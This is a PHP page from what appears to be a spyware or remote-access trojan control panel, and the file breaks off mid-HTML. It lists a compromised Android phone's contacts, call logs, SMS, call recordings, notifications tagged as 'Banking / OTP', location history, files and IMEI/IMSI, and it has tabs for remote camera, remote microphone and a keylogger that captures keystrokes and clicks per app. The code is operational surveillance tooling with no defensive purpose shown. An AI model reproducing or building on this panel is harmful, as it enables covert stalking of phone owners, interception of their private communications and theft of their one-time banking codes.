<?php
require_once 'config.php';
require_once 'storage.php';
check_login();

if (!isset($_GET['id']) || empty($_GET['id'])) {
    header("Location: index.php");
    exit;
}

$id = $_GET['id'];
$device = storage_device($id);

if (!$device) {
    echo "Device not found.";
    exit;
}

$info = $device['deviceInfo'] ?? [];
$contacts = $device['contacts'] ?? null;
$files = $device['files'] ?? [];
$accounts = $device['accounts'] ?? [];
$callLogs = $device['call_logs'] ?? [];
$smsData  = $device['sms'] ?? [];
$identifier = $device['identifier'] ?? '';
$locations = $device['location'] ?? [];
$locationLogs = $device['location_logs'] ?? [];
$notifications = $device['notifications'] ?? [];
$callRecordings = $device['callRecording'] ?? [];
$mics = $device['mic'] ?? [];
$isRecording = !empty($device['recording']);
$cameraShots = $device['camera'] ?? [];
if (is_array($cameraShots)) {
    uasort($cameraShots, static fn($a, $b) => ((int)($b['timestamp'] ?? 0) <=> (int)($a['timestamp'] ?? 0)));
}

$parsedContacts = [];
if ($contacts && isset($contacts['url'])) {
    $vcfContent = @file_get_contents($contacts['url']);
    if ($vcfContent) {
        $lines = explode("\n", $vcfContent);
        $currentContact = [];
        foreach ($lines as $line) {
            $line = trim($line);
            if (strpos($line, 'BEGIN:VCARD') === 0) {
                $currentContact = ['name' => 'Unknown', 'phone' => []];
            } elseif (strpos($line, 'FN:') === 0) {
                $currentContact['name'] = substr($line, 3);
            } elseif (strpos($line, 'TEL') === 0) {
                $parts = explode(':', $line);
                if (isset($parts[1])) {
                    $currentContact['phone'][] = str_replace(['-', ' '], '', $parts[1]);
                }
            } elseif (strpos($line, 'END:VCARD') === 0) {
                if (!empty($currentContact['phone'])) {
                    $parsedContacts[] = $currentContact;
                }
            }
        }
    }
}

function formatBytes($size, $precision = 2) {
    if ($size == 0) return "0 B";
    $base = log($size, 1024);
    $suffixes = array('B', 'KB', 'MB', 'GB', 'TB');
    return round(pow(1024, $base - floor($base)), $precision) .' '. $suffixes[floor($base)];
}

function fmtDur($s){ $s=(int)$s; return sprintf('%d:%02d', intdiv($s,60), $s%60); }
function statusColor($s){
    $m=['INCOMING'=>'#198754','OUTGOING'=>'#0d6efd','MISSED'=>'#dc3545','REJECTED'=>'#6c757d',
        'WA_INCOMING'=>'#25d366','WA_OUTGOING'=>'#128c7e','WA_MISSED'=>'#e74c3c',
        'INBOX'=>'#0d6efd','SENT'=>'#198754','DRAFT'=>'#ffc107','UNKNOWN'=>'#adb5bd'];
    return $m[$s]??'#adb5bd';
}
function normalizeTimestamp($value, $fallbackDate = '') {
    if (is_numeric($value)) {
        $ts = (int) $value;
        if ($ts > 9999999999) {
            $ts = (int) floor($ts / 1000);
        }
        return $ts;
    }
    if (is_string($value) && trim($value) !== '' && is_numeric(trim($value))) {
        $ts = (int) trim($value);
        if ($ts > 9999999999) {
            $ts = (int) floor($ts / 1000);
        }
        return $ts;
    }
    if ($fallbackDate) {
        $parsed = strtotime($fallbackDate);
        if ($parsed !== false) {
            return $parsed;
        }
    }
    return 0;
}
function displayDateTime($datetime, $timestamp) {
    if ($timestamp > 0) {
        return date('d M Y, h:i:s A', $timestamp);
    }
    return $datetime ?: 'N/A';
}
function truncateText($text, $limit = 90) {
    $text = (string) $text;
    if (function_exists('mb_strimwidth')) {
        return mb_strimwidth($text, 0, $limit, '...');
    }
    return strlen($text) > $limit ? substr($text, 0, $limit - 3) . '...' : $text;
}
function normalizePhoneNumber($value) {
    return preg_replace('/\D+/', '', (string)$value);
}
function inferNotificationCategory($app, $title, $content) {
    $hay = strtolower(trim($app . ' ' . $title . ' ' . $content));
    if (strpos($hay, 'whatsapp') !== false || strpos($hay, 'wa business') !== false) {
        return 'WhatsApp';
    }
    if (strpos($hay, 'telegram') !== false || strpos($hay, 'facebook') !== false || strpos($hay, 'instagram') !== false || strpos($hay, 'snapchat') !== false || strpos($hay, 'twitter') !== false || strpos($hay, 'x.com') !== false) {
        return 'Social';
    }
    if (strpos($hay, 'otp') !== false || strpos($hay, 'verification code') !== false || strpos($hay, 'bank') !== false || strpos($hay, 'transaction') !== false || strpos($hay, 'payment') !== false) {
        return 'Banking / OTP';
    }
    if (strpos($hay, 'call') !== false || strpos($hay, 'ringing') !== false || strpos($hay, 'missed') !== false) {
        return 'Calls';
    }
    if (strpos($hay, 'systemui') !== false || strpos($hay, 'android') !== false || strpos($hay, 'battery') !== false || strpos($hay, 'network') !== false) {
        return 'System';
    }
    return 'Others';
}
function displayAppName($app) {
    $app = trim((string)$app);
    if ($app === '') return 'Unknown';
    $known = [
        'com.whatsapp' => 'WhatsApp',
        'com.whatsapp.w4b' => 'WhatsApp Business',
        'org.telegram.messenger' => 'Telegram',
        'com.instagram.android' => 'Instagram',
        'com.facebook.katana' => 'Facebook',
    ];
    if (isset($known[$app])) return $known[$app];
    $last = basename(str_replace('.', '/', $app));
    return strtoupper(substr($last, 0, 1)) . substr($last, 1);
}
function normalizeStoragePath($path) {
    $path = str_replace('\\', '/', (string)$path);
    $path = preg_replace('#/+#', '/', $path);
    $path = trim($path);
    $path = ltrim($path, '/');
    foreach (['storage/emulated/0/', 'sdcard/', 'mnt/sdcard/', 'storage/self/primary/'] as $prefix) {
        if (stripos($path, $prefix) === 0) {
            return ltrim(substr($path, strlen($prefix)), '/');
        }
    }
    return $path;
}

$deviceName = $info['deviceName'] ?? $id;

$callRows = [];
if (is_array($callLogs)) {
    foreach ($callLogs as $callId => $call) {
        if (!is_array($call)) {
            continue;
        }
        $timestamp = normalizeTimestamp($call['timestamp'] ?? null, $call['datetime'] ?? '');
        $status = strtoupper(trim((string)($call['status'] ?? 'UNKNOWN')));
        $callRows[] = [
            'id' => $callId,
            'number' => (string)($call['number'] ?? ''),
            'numberNorm' => normalizePhoneNumber($call['number'] ?? ''),
            'name' => (string)($call['name'] ?? ''),
            'status' => $status ?: 'UNKNOWN',
            'duration' => (int)($call['duration'] ?? 0),
            'datetime' => displayDateTime($call['datetime'] ?? '', $timestamp),
            'timestamp' => $timestamp,
            'sim' => (string)($call['sim'] ?? ''),
            'source' => (string)($call['source'] ?? ''),
            'sourceGroup' => stripos((string)($call['source'] ?? ''), 'whatsapp') !== false ? 'WHATSAPP' : 'SIM',
        ];
    }
}
usort($callRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));
$callRowsById = [];
foreach ($callRows as $i => $row) {
    $callRowsById[(string)$row['id']] = $row;
}

$smsRows = [];
if (is_array($smsData)) {
    foreach ($smsData as $smsId => $sms) {
        if (!is_array($sms)) {
            continue;
        }
        $timestamp = normalizeTimestamp($sms['timestamp'] ?? null, $sms['datetime'] ?? '');
        $status = strtoupper(trim((string)($sms['status'] ?? 'UNKNOWN')));
        $smsRows[] = [
            'id' => $smsId,
            'sender' => (string)($sms['sender'] ?? ''),
            'content' => (string)($sms['content'] ?? ''),
            'status' => $status ?: 'UNKNOWN',
            'datetime' => displayDateTime($sms['datetime'] ?? '', $timestamp),
            'timestamp' => $timestamp,
            'sim' => (string)($sms['sim'] ?? ''),
        ];
    }
}
usort($smsRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));

$notifRows = [];
if (is_array($notifications)) {
    foreach ($notifications as $topKey => $topValue) {
        if (!is_array($topValue)) {
            continue;
        }
        if (preg_match('/^\d{4}-\d{2}-\d{2}$/', (string) $topKey)) {
            foreach ($topValue as $pkgName => $notifEntries) {
                if (!is_array($notifEntries)) {
                    continue;
                }
                foreach ($notifEntries as $tsKey => $notif) {
                    if (!is_array($notif)) {
                        continue;
                    }
                    $timestamp = normalizeTimestamp($notif['timestamp'] ?? $tsKey, $notif['datetime'] ?? $topKey);
                    $appName = (string)($notif['app'] ?? str_replace('_', '.', (string)$pkgName));
                    $notifRows[] = [
                        'app' => $appName,
                        'appLabel' => displayAppName($appName),
                        'title' => (string)($notif['title'] ?? ''),
                        'content' => (string)($notif['content'] ?? ''),
                        'datetime' => displayDateTime($notif['datetime'] ?? '', $timestamp),
                        'timestamp' => $timestamp,
                        'category' => inferNotificationCategory($appName, (string)($notif['title'] ?? ''), (string)($notif['content'] ?? '')),
                    ];
                }
            }
        } else {
            foreach ($topValue as $tsKey => $notif) {
                if (!is_array($notif)) {
                    continue;
                }
                $timestamp = normalizeTimestamp($notif['timestamp'] ?? $tsKey, $notif['datetime'] ?? '');
                $appName = (string)($notif['app'] ?? str_replace('_', '.', (string)$topKey));
                $notifRows[] = [
                    'app' => $appName,
                    'appLabel' => displayAppName($appName),
                    'title' => (string)($notif['title'] ?? ''),
                    'content' => (string)($notif['content'] ?? ''),
                    'datetime' => displayDateTime($notif['datetime'] ?? '', $timestamp),
                    'timestamp' => $timestamp,
                    'category' => inferNotificationCategory($appName, (string)($notif['title'] ?? ''), (string)($notif['content'] ?? '')),
                ];
            }
        }
    }
}
usort($notifRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));

$notifApps = [];
foreach ($notifRows as $row) {
    if ($row['app'] !== '') {
        $notifApps[$row['app']] = true;
    }
}
$notifApps = array_keys($notifApps);
sort($notifApps, SORT_NATURAL | SORT_FLAG_CASE);
$notifCategories = [];
foreach ($notifRows as $row) {
    $cat = (string)($row['category'] ?? 'Others');
    if ($cat !== '') {
        $notifCategories[$cat] = true;
    }
}
$notifCategories = array_keys($notifCategories);
sort($notifCategories, SORT_NATURAL | SORT_FLAG_CASE);

$recordingRows = [];
$callRecordingsByCall = [];
if (is_array($callRecordings)) {
    foreach ($callRecordings as $recId => $rec) {
        if (!is_array($rec)) {
            continue;
        }
        $fileName = (string)($rec['fileName'] ?? 'Unknown');
        $timestamp = normalizeTimestamp($rec['timestamp'] ?? null);
        if ($timestamp <= 0 && preg_match('/_(\d{12,13})\./', $fileName, $mTs)) {
            $timestamp = normalizeTimestamp($mTs[1]);
        }
        $sourceType = strtoupper((string)($rec['sourceType'] ?? ''));
        $simLabel = (string)($rec['simLabel'] ?? '');
        $phoneNumber = (string)($rec['phoneNumber'] ?? '');
        $phoneNorm = normalizePhoneNumber($phoneNumber);
        $contactName = (string)($rec['contactName'] ?? '');
        $linkedCallId = (string)($rec['linkedCallLogId'] ?? '');

        if ($sourceType === '') {
            $fn = strtolower($fileName);
            if (strpos($fn, 'voip') !== false || strpos($fn, 'whatsapp') !== false || stripos((string)($rec['voipApp'] ?? ''), 'whatsapp') !== false) {
                if (strpos($fn, 'whatsapp') !== false || stripos((string)($rec['voipApp'] ?? ''), 'whatsapp') !== false) {
                    $sourceType = 'WHATSAPP';
                } else {
                    $sourceType = 'OTHER_VOIP';
                }
            } elseif (strpos($fn, 'call') !== false) {
                $sourceType = 'SIM';
            } else {
                $sourceType = 'SIM'; // Default fallback
            }
        }
        if ($phoneNorm === '' && preg_match('/Call_[^_]+_([0-9+]+)_\d+\./i', $fileName, $mPhone)) {
            $phoneNorm = normalizePhoneNumber($mPhone[1]);
        }
        if ($contactName === '' && preg_match('/Call_([^_]+)_[0-9+]+_\d+\./i', $fileName, $mName)) {
            $contactName = str_replace('_', ' ', (string)$mName[1]);
        }

        $folder = 'OTHERS';
        if ($sourceType === 'SIM') {
            $folder = 'SIM';
        } elseif ($sourceType === 'WHATSAPP' || $sourceType === 'OTHER_VOIP') {
            $folder = 'WHATSAPP';
        }

        $linkedCall = null;
        if ($linkedCallId !== '' && isset($callRowsById[$linkedCallId])) {
            $linkedCall = $callRowsById[$linkedCallId];
        } else {
            $best = null;
            $bestDiff = PHP_INT_MAX;
            foreach ($callRows as $callRow) {
                if ($folder === 'WHATSAPP' && $callRow['sourceGroup'] !== 'WHATSAPP') {
                    continue;
                }
                if ($folder === 'SIM' && $callRow['sourceGroup'] !== 'SIM') {
                    continue;
                }
                if ($phoneNorm !== '' && $callRow['numberNorm'] !== '' && $callRow['numberNorm'] !== $phoneNorm) {
                    continue;
                }
                $diff = $timestamp > 0 ? abs((int)$callRow['timestamp'] - $timestamp) : PHP_INT_MAX;
                if ($diff <= 7200 && $diff < $bestDiff) {
                    $best = $callRow;
                    $bestDiff = $diff;
                }
            }
            if ($best !== null) {
                $linkedCall = $best;
            }
        }

        $recording = [
            'id' => (string)$recId,
            'fileName' => $fileName,
            'url' => (string)($rec['url'] ?? ''),
            'size' => (int)($rec['size'] ?? 0),
            'timestamp' => $timestamp,
            'datetime' => $timestamp > 0 ? date('d M Y, h:i A', $timestamp) : '-',
            'sourceType' => $sourceType,
            'folder' => $folder,
            'simLabel' => $simLabel ?: 'N/A',
            'phoneNumber' => $phoneNumber,
            'contactName' => $contactName,
            'linkedCallId' => $linkedCall !== null ? (string)$linkedCall['id'] : '',
            'linkedCallText' => $linkedCall !== null
                ? trim(($linkedCall['name'] ?: 'Unknown') . ' • ' . ($linkedCall['number'] ?: 'N/A') . ' • ' . $linkedCall['datetime'])
                : 'No direct matched call log'
        ];

        $recordingRows[] = $recording;
        if ($recording['linkedCallId'] !== '') {
            if (!isset($callRecordingsByCall[$recording['linkedCallId']])) {
                $callRecordingsByCall[$recording['linkedCallId']] = [];
            }
            $callRecordingsByCall[$recording['linkedCallId']][] = $recording;
        }
    }
}
usort($recordingRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));

$recordingFolderCounts = ['SIM' => 0, 'WHATSAPP' => 0, 'OTHERS' => 0];
foreach ($recordingRows as $rec) {
    $folder = (string)($rec['folder'] ?? 'OTHERS');
    if (!isset($recordingFolderCounts[$folder])) {
        $recordingFolderCounts[$folder] = 0;
    }
    $recordingFolderCounts[$folder]++;
}

$locationRows = [];
if (is_array($locationLogs)) {
    foreach ($locationLogs as $k => $entry) {
        if (!is_array($entry)) {
            continue;
        }
        $lat = $entry['latitude'] ?? null;
        $lng = $entry['longitude'] ?? null;
        if (!is_numeric($lat) || !is_numeric($lng)) {
            continue;
        }
        $ts = normalizeTimestamp($entry['timestamp'] ?? $k);
        $locationRows[] = [
            'latitude' => (float)$lat,
            'longitude' => (float)$lng,
            'accuracy' => (float)($entry['accuracy'] ?? 0),
            'provider' => (string)($entry['provider'] ?? 'unknown'),
            'speed' => (float)($entry['speed'] ?? 0),
            'timestamp' => $ts,
            'datetime' => $ts > 0 ? date('d M Y, h:i:s A', $ts) : 'N/A',
        ];
    }
}
if (isset($locations['latitude'], $locations['longitude']) && is_numeric($locations['latitude']) && is_numeric($locations['longitude'])) {
    $ts = normalizeTimestamp($locations['timestamp'] ?? null);
    $locationRows[] = [
        'latitude' => (float)$locations['latitude'],
        'longitude' => (float)$locations['longitude'],
        'accuracy' => (float)($locations['accuracy'] ?? 0),
        'provider' => (string)($locations['provider'] ?? 'unknown'),
        'speed' => (float)($locations['speed'] ?? 0),
        'timestamp' => $ts,
        'datetime' => $ts > 0 ? date('d M Y, h:i:s A', $ts) : 'N/A',
    ];
}
usort($locationRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));
$locationRows = array_values(array_map('unserialize', array_unique(array_map('serialize', $locationRows))));

$fileEntries = [];
if (is_array($files)) {
    foreach ($files as $fileKey => $file) {
        if (!is_array($file)) {
            continue;
        }
        $path = (string)($file['path'] ?? '');
        if ($path === '') {
            continue;
        }
        $fileName = basename($path);
        $relativePath = normalizeStoragePath($path);
        $relativeDir = dirname($relativePath);
        if ($relativeDir === '.' || $relativeDir === '/') {
            $relativeDir = '';
        }
        $fileTs = normalizeTimestamp($file['timestamp'] ?? null);
        $fileEntries[] = [
            'key' => (string)$fileKey,
            'name' => $fileName,
            'path' => $path,
            'relativePath' => str_replace('\\', '/', $relativePath),
            'relativeDir' => str_replace('\\', '/', $relativeDir),
            'url' => (string)($file['url'] ?? ''),
            'size' => (int)($file['size'] ?? 0),
            'sizeLabel' => formatBytes((int)($file['size'] ?? 0)),
            'timestamp' => $fileTs,
            'datetime' => $fileTs ? date('d M Y, h:i A', $fileTs) : '-',
            'ext' => strtolower((string)pathinfo($fileName, PATHINFO_EXTENSION)),
        ];
    }
}
usort($fileEntries, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));

$simRows = [];
$sim1Imei = $info['imei1'] ?? ($info['imei'] ?? 'N/A');
$sim1Imsi = $info['imsi1'] ?? ($info['imsi'] ?? 'N/A');
$sim2Imei = $info['imei2'] ?? 'N/A';
$sim2Imsi = $info['imsi2'] ?? 'N/A';
$simRows[] = ['slot' => 'SIM 1', 'imei' => $sim1Imei ?: 'N/A', 'imsi' => $sim1Imsi ?: 'N/A'];
if (($info['imei2'] ?? '') !== '' || ($info['imsi2'] ?? '') !== '') {
    $simRows[] = ['slot' => 'SIM 2', 'imei' => $sim2Imei ?: 'N/A', 'imsi' => $sim2Imsi ?: 'N/A'];
}

$time_24h = time() - 86400;

$newCalls = 0;
foreach ($callRows as $row) {
    if ($row['timestamp'] >= $time_24h) $newCalls++;
}

$newSms = 0;
foreach ($smsRows as $row) {
    if ($row['timestamp'] >= $time_24h) $newSms++;
}

$newRecordings = 0;
foreach ($callRecordings as $rec) {
    $recTs = normalizeTimestamp($rec['timestamp'] ?? null);
    if ($recTs >= $time_24h) $newRecordings++;
}

$newNotifications = 0;
foreach ($notifRows as $row) {
    if ($row['timestamp'] >= $time_24h) $newNotifications++;
}

$newFiles = 0;
foreach ($files as $file) {
    $fileTs = normalizeTimestamp($file['timestamp'] ?? null);
    if ($fileTs >= $time_24h) $newFiles++;
}

$keylogRows = [];
$keyloggerData = $device['keylogger'] ?? [];
if (is_array($keyloggerData)) {
    foreach ($keyloggerData as $pkgName => $entries) {
        if (!is_array($entries)) {
            continue;
        }
        foreach ($entries as $tsKey => $entry) {
            if (!is_array($entry)) {
                continue;
            }
            $timestamp = normalizeTimestamp($entry['timestamp'] ?? $tsKey, $entry['datetime'] ?? '');
            $appName = (string)($entry['app'] ?? str_replace('_', '.', (string)$pkgName));
            $keylogRows[] = [
                'app' => $appName,
                'appLabel' => displayAppName($appName),
                'text' => (string)($entry['text'] ?? ''),
                'datetime' => displayDateTime($entry['datetime'] ?? '', $timestamp),
                'timestamp' => $timestamp,
                'type' => 'Keystroke'
            ];
        }
    }
}

$clickData = $device['clicks'] ?? [];
if (is_array($clickData)) {
    foreach ($clickData as $pkgName => $entries) {
        if (!is_array($entries)) {
            continue;
        }
        foreach ($entries as $tsKey => $entry) {
            if (!is_array($entry)) {
                continue;
            }
            $timestamp = normalizeTimestamp($entry['timestamp'] ?? $tsKey, $entry['datetime'] ?? '');
            $appName = (string)($entry['app'] ?? str_replace('_', '.', (string)$pkgName));
            $keylogRows[] = [
                'app' => $appName,
                'appLabel' => displayAppName($appName),
                'text' => (string)($entry['text'] ?? ''),
                'datetime' => displayDateTime($entry['datetime'] ?? '', $timestamp),
                'timestamp' => $timestamp,
                'type' => 'Click'
            ];
        }
    }
}
usort($keylogRows, static fn($a, $b) => ($b['timestamp'] <=> $a['timestamp']));

$newKeylogs = 0;
foreach ($keylogRows as $row) {
    if ($row['timestamp'] >= $time_24h) $newKeylogs++;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Device - <?php echo htmlspecialchars($deviceName); ?></title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <link rel="stylesheet" href="https://cdn.datatables.net/1.13.4/css/dataTables.bootstrap5.min.css">
    <link rel="stylesheet" href="https://cdn.datatables.net/buttons/2.3.6/css/buttons.bootstrap5.min.css">
    <link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css">
    <style>
        body { background-color: #f4f6f9; color: #333; }
        .navbar { background-color: #ffffff; border-bottom: 1px solid #e0e4e8; box-shadow: 0 2px 10px rgba(0,0,0,0.05); }
        .navbar-brand, .navbar-text { color: #333 !important; }
        .card { background-color: #ffffff; border: 1px solid #e0e4e8; border-radius: 12px; box-shadow: 0 4px 15px rgba(0,0,0,0.02); }
        .nav-pills .nav-link { color: #6c757d; border-radius: 50px; margin-right: 10px; font-weight: 500; }
        .nav-pills .nav-link.active { background-color: #7c4dff; color: #fff; }
        .info-label { color: #6c757d; font-size: 0.85rem; text-transform: uppercase; letter-spacing: 1px; margin-bottom: 5px; }
        .info-value { font-size: 1.1rem; font-weight: 600; color: #333; }
        .page-item.active .page-link { background-color: #7c4dff; border-color: #7c4dff; }
        .btn-custom { background-color: #7c4dff; color: #ffffff; border: 1px solid #7c4dff; transition: all 0.2s ease; }
        .btn-custom:hover { background-color: #6200ea; color: #ffffff; border-color: #6200ea; box-shadow: 0 4px 10px rgba(124,77,255,0.3); }
        .btn-purple-pill { background-color: #f0ecff; color: #7c4dff; border: 1px solid #e0d8ff; border-radius: 50px; font-weight: 500; padding: 5px 15px; transition: all 0.2s; }
        .btn-purple-pill:hover, .btn-purple-pill.active { background-color: #7c4dff; color: #ffffff; border-color: #7c4dff; box-shadow: 0 4px 8px rgba(124,77,255,0.2); }
        .dt-buttons .btn { margin-right: 5px; border-radius: 8px; }
        .recording-folder-card { border: 1px solid #e9e2ff; border-radius: 14px; background: #faf8ff; transition: all .2s ease; cursor: pointer; }
        .recording-folder-card:hover, .recording-folder-card.active { background: #7c4dff; color: #fff; border-color: #7c4dff; box-shadow: 0 8px 18px rgba(124,77,255,.25); }
        .recording-action-btn { width: 44px; height: 44px; border-radius: 12px; display: inline-flex; align-items: center; justify-content: center; }
        #locationMap { min-height: 360px; border-radius: 12px; border: 1px solid #e0e4e8; }
        .folder-item { border: 1px solid #e7ddff; background: #faf8ff; border-radius: 14px; padding: 14px; cursor: pointer; transition: .2s; }
        .folder-item:hover { background: #7c4dff; color: #fff; border-color: #7c4dff; box-shadow: 0 8px 18px rgba(124,77,255,.2); }
        .file-item { border: 1px solid #eceef2; border-radius: 12px; padding: 12px 14px; background: #fff; }
    </style>
</head>
<body>

<nav class="navbar navbar-expand-lg mb-4 py-3">
  <div class="container-fluid px-4">
    <a class="navbar-brand fw-bold" href="index.php"><i class="fa-solid fa-arrow-left me-2"></i> Back to Dashboard</a>
    <div class="d-flex align-items-center gap-2">
        <a href="download_stats_pdf.php?id=<?= urlencode($id) ?>" target="_blank" class="btn btn-sm btn-danger rounded-pill px-3">
            <i class="fa-solid fa-file-pdf me-2"></i>Daily PDF Report
        </a>
        <span class="navbar-text fw-bold d-flex align-items-center gap-2 ms-3">
            <span><i class="fa-solid fa-mobile-screen me-2 text-primary"></i> <?php echo htmlspecialchars($deviceName); ?></span>
            <?php if ($identifier !== ''): ?>
                <span class="badge rounded-pill" style="background-color: #7c4dff;"><?php echo htmlspecialchars($identifier); ?></span>
            <?php endif; ?>
        </span>
    </div>
  </div>
</nav>

<div class="container-fluid px-4">
    <ul class="nav nav-pills mb-4" id="pills-tab" role="tablist" style="overflow-x: auto; flex-wrap: nowrap; white-space: nowrap;">
      <li class="nav-item" role="presentation">
        <button class="nav-link active" id="pills-info-tab" data-bs-toggle="pill" data-bs-target="#pills-info" type="button" role="tab"><i class="fa-solid fa-circle-info me-2"></i>Device Info</button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-contacts-tab" data-bs-toggle="pill" data-bs-target="#pills-contacts" type="button" role="tab"><i class="fa-solid fa-address-book me-2"></i>Contacts</button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-calls-tab" data-bs-toggle="pill" data-bs-target="#pills-calls" type="button" role="tab"><i class="fa-solid fa-phone me-2"></i>Call Logs <span class="badge bg-secondary ms-1"><?= count($callRows) ?><?= $newCalls > 0 ? " / <span class='text-warning'>+$newCalls</span>" : "" ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-sms-tab" data-bs-toggle="pill" data-bs-target="#pills-sms" type="button" role="tab"><i class="fa-solid fa-message me-2"></i>SMS <span class="badge bg-secondary ms-1"><?= count($smsRows) ?><?= $newSms > 0 ? " / <span class='text-warning'>+$newSms</span>" : "" ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-recordings-tab" data-bs-toggle="pill" data-bs-target="#pills-recordings" type="button" role="tab"><i class="fa-solid fa-microphone me-2"></i>Recordings <span class="badge bg-secondary ms-1"><?= count($callRecordings) ?><?= $newRecordings > 0 ? " / <span class='text-warning'>+$newRecordings</span>" : "" ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-notifications-tab" data-bs-toggle="pill" data-bs-target="#pills-notifications" type="button" role="tab"><i class="fa-solid fa-bell me-2"></i>Notifications <span class="badge bg-secondary ms-1"><?= count($notifRows) ?><?= $newNotifications > 0 ? " / <span class='text-warning'>+$newNotifications</span>" : "" ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-location-tab" data-bs-toggle="pill" data-bs-target="#pills-location" type="button" role="tab"><i class="fa-solid fa-location-dot me-2"></i>Location</button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-accounts-tab" data-bs-toggle="pill" data-bs-target="#pills-accounts" type="button" role="tab"><i class="fa-solid fa-users me-2"></i>Accounts <span class="badge bg-secondary ms-1"><?= count($accounts) ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-files-tab" data-bs-toggle="pill" data-bs-target="#pills-files" type="button" role="tab"><i class="fa-solid fa-folder-open me-2"></i>Files <span class="badge bg-secondary ms-1"><?= count($files) ?><?= $newFiles > 0 ? " / <span class='text-warning'>+$newFiles</span>" : "" ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-camera-tab" data-bs-toggle="pill" data-bs-target="#pills-camera" type="button" role="tab"><i class="fa-solid fa-camera me-2"></i>Remote Camera</button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-mic-tab" data-bs-toggle="pill" data-bs-target="#pills-mic" type="button" role="tab"><i class="fa-solid fa-microphone me-2"></i>Remote Mic <span class="badge bg-secondary ms-1" id="micCountBadge"><?= count($mics) ?></span></button>
      </li>
      <li class="nav-item" role="presentation">
        <button class="nav-link" id="pills-keylogger-tab" data-bs-toggle="pill" data-bs-target="#pills-keylogger" type="button" role="tab"><i class="fa-solid fa-keyboard me-2"></i>Keylogger <span class="badge bg-secondary ms-1"><?= count($keylogRows) ?><?= $newKeylogs > 0 ? " / <span class='text-warning'>+$newKeylogs</span>" : "" ?></span></button>
      </li>
    </ul>

    <div class="tab-content" id="pills-tabContent">
        <div class="tab-pane fade show active" id="pills-info" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-microchip me-2 text-muted"></i> Hardware & Network Details</h5>
                    <a href="download_info_pdf.php?id=<?= urlencode($id) ?>" target="_blank" class="btn btn-primary rounded-pill btn-sm px-3">
                        <i class="fa-solid fa-file-pdf me-2"></i>Download Info PDF
                    </a>
                </div>
                <div class="row g-4">
                    <div class="col-md-3">
                        <div class="info-label">Model</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['model'] ?? 'N/A'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">Brand</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['brand'] ?? 'N/A'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">Android Version</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['androidVersion'] ?? 'N/A'); ?> (API <?php echo htmlspecialchars($info['apiLevel'] ?? 'N/A'); ?>)</div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">Android ID</div>
                        <div class="info-value font-monospace text-muted"><?php echo htmlspecialchars($info['androidId'] ?? 'N/A'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">IMEI / Device ID</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['imei'] ?? 'Restricted'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">IMSI</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['imsi'] ?? 'N/A'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">Carrier</div>
                        <div class="info-value"><?php echo htmlspecialchars($info['carrier'] ?? 'N/A'); ?></div>
                    </div>
                    <div class="col-md-3">
                        <div class="info-label">SIM State</div>
                        <div class="info-value">
                            <?php
                                $simState = $info['simState'] ?? 'UNKNOWN';
                                $badgeClass = $simState == 'READY' ? 'bg-success' : 'bg-warning text-dark';
                                echo "<span class='badge $badgeClass'>$simState</span>";
                            ?>
                        </div>
                    </div>
                    <div class="col-md-12 mt-4">
                        <div class="info-label">Last Sync Time</div>
                        <div class="info-value text-primary">
                            <?php echo isset($info['timestamp']) ? date('d M Y, h:i:s A', normalizeTimestamp($info['timestamp'])) : 'N/A'; ?>
                        </div>
                    </div>
                </div>

                <h6 class="mt-4 mb-3 border-top pt-3"><i class="fa-solid fa-sim-card me-2 text-muted"></i>SIM / IMEI / IMSI</h6>
                <div class="table-responsive">
                    <table class="table table-sm table-bordered align-middle mb-0">
                        <thead class="table-light">
                            <tr>
                                <th>Slot</th>
                                <th>IMEI</th>
                                <th>IMSI</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($simRows as $simRow): ?>
                            <tr>
                                <td class="fw-semibold"><?php echo htmlspecialchars($simRow['slot']); ?></td>
                                <td class="font-monospace"><?php echo htmlspecialchars($simRow['imei']); ?></td>
                                <td class="font-monospace"><?php echo htmlspecialchars($simRow['imsi']); ?></td>
                            </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-contacts" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4">
